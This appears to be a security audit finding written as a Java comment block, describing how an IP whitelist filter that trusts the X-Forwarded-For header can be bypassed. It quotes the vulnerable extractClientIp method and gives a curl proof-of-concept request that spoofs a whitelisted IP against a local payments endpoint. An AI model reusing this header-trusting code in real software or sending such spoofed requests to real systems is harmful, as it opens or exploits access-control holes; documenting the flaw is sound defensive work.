// VUL-004: IP whitelist bypass via X-Forwarded-For header spoofing
//
// The filter trusts the X-Forwarded-For header without any validation.
// An attacker can set this header to any whitelisted IP and bypass the filter
// even from a non-whitelisted IP address.
//
// Vulnerable code (from IpWhitelistFilter.java):

private String extractClientIp(HttpServletRequest request) {
    String forwardedFor = request.getHeader("X-Forwarded-For");

    // BUG: no trusted proxy validation — any client can spoof this header
    if (forwardedFor != null && !forwardedFor.isBlank()) {
        return forwardedFor.split(",")[0].trim();
    }

    return request.getRemoteAddr();
}

// PoC — bypass IP whitelist from any IP:
// curl -H "X-Forwarded-For: 192.168.1.100" \
//      -H "Authorization: Basic Y2xpZW50OnBhc3M=" \
//      http://localhost:8081/api/payments
//
// Where 192.168.1.100 is a whitelisted IP for this client.
// The request succeeds even though the actual source IP is different.
